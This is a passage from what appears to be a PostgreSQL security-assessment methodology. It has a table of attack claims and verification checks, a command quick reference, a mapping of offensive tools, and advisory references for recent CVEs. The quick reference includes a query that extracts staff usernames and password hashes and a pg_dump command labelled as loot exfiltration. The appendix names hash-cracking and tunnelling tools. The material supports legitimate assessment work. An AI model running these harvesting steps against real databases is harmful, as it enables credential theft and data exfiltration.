| Input reaching `psql` can break out of quoting into meta-commands | client/libpq is at or above the Feb-2025 floor and the encoding boundary holds against a crafted value (Phase 6e) |
| Restoring the target's dump executes its code on my host | origin is at or above the Aug-2025 floor, or the dump is restored with `pg_restore --dbname` into a disposable instance (Phase 6f) |
| `pg_hba.conf` grants a free or replayable login | no `trust`/`peer`-on-a-reachable-identity line precedes the restrictive records; method is `scram-sha-256`, not `md5`/`trust` (Phase 8) |
| File-vs-running-config drift hides a weaker live posture | `pg_hba_file_rules` / `pg_settings` match the on-disk files (Phase 8) |

The claim you can rarely close from outside the host is the server's exact **patch level** against the full 2025–2026 cluster — if you cannot read `server_version` or the packages, name it as a residual: "an unverified minor below the Nov-2026 floor is assumed exploitable by a `CREATE`-privileged role."

## Command quick reference

```bash
psql -h 127.0.0.1 -U postgres -d db            # TCP login
psql -h /tmp -U postgres                        # socket dir connect
PGPASSWORD='x' psql -U dbuser -W -H localhost -p 5432 db
psql -U role -d db -c "select username,password from auth_user where is_staff;"   # field-observed
psql -U role -d db -f script.sql                # file execution [upstream]
pg_dump -U postgres db > out.sql                # loot exfil (observed marker)
```

## Appendix A — Tool mapping (prose)

- **psql** — the universal client; meta-commands `\du \dt \list \i \copy`; flags `-h -p -U -d -W -c -f`.
- **pg_dump / pg_restore** — structured loot and cross-host moves.
- **hashcat / John** — cracking harvested pg password hashes (`md5<md5(user+pass)>` verifiers; scram verifiers are not directly crackable offline).
- **chisel / ssh -L** — reaching loopback/internal 5432 (field-observed).
- **Metasploit `postgres` modules** — auxiliary scanners for version/creds when 5432 is exposed.
- **sqlmap** — drives the Phase 6b ladder against SQLi endpoints (`--dbms=postgresql`, stacked queries).

## References

Primary sources consulted for this methodology; all advisory pages accessed 2026-12-03. Gate every version claim on postgresql.org/support/security, not on third-party summaries.

- PostgreSQL docs — `COPY` (server-side file/program privilege rule) — https://www.postgresql.org/docs/current/sql-copy.html
- PostgreSQL docs — `pg_hba.conf` (first-match semantics, methods) — https://www.postgresql.org/docs/current/auth-pg-hba-conf.html
- PostgreSQL docs — `CREATE EXTENSION` (trusted-extension Caution) — https://www.postgresql.org/docs/current/sql-createextension.html
- PostgreSQL docs — large objects (`lo_import`/`lo_export`) — https://www.postgresql.org/docs/current/lo-funcs.html
- PostgreSQL docs — psql meta-commands (`\!`, `\gexec`, `\copy`, `\i`) — https://www.postgresql.org/docs/current/app-psql.html
- PostgreSQL Security Information (authoritative CVE index) — https://www.postgresql.org/support/security/
- CVE-2026-6460 — type confusion after `ALTER … SET DATA TYPE`, code as OS user (CVSS 8.8; fixed 18.7/17.12/16.16/15.20/14.25) — https://www.postgresql.org/support/security/CVE-2026-6460/
- CVE-2025-8714 — pg_dump/pg_dumpall restore-time psql meta-command execution (CVSS 8.8; fixed 17.6/16.10/15.14/14.19/13.22) — https://www.postgresql.org/support/security/CVE-2025-8714/
- CVE-2025-8715 — pg_dump newline-in-object-name → restore-time execution / target SQLi (CVSS 8.8) — https://www.postgresql.org/support/security/CVE-2025-8715/
- CVE-2025-8713 — optimizer-statistics leak past view ACLs / row security (CVSS 3.1) — https://www.postgresql.org/support/security/CVE-2025-8713/
- CVE-2025-1094 — libpq quoting bypass via invalid-encoding input → SQLi / psql client RCE (CVSS 8.1; fixed 17.3/16.7/15.11/14.16/13.19) — https://www.postgresql.org/support/security/CVE-2025-1094/
- CVE-2024-10979 — PL/Perl process-environment manipulation → code execution (CVSS 8.8; fixed 17.1/16.5/15.9/14.14/13.17/12.21) — https://www.postgresql.org/support/security/CVE-2024-10979/
- CVE-2023-39417 — extension-script SQL injection → code as bootstrap superuser (fixed 11.21/12.16/13.12/14.9/15.4) — https://www.postgresql.org/support/security/CVE-2023-39417/
- Rapid7 — CVE-2025-1094 discovery context (BeyondTrust CVE-2024-12356 chain) — https://www.rapid7.com/db/vulnerabilities/postgres-cve-2025-1094
- PostgreSQL November 2026 release announcement (52 CVEs; 18.7/17.12/16.16/15.20/14.25) — https://www.postgresql.org/about/news/
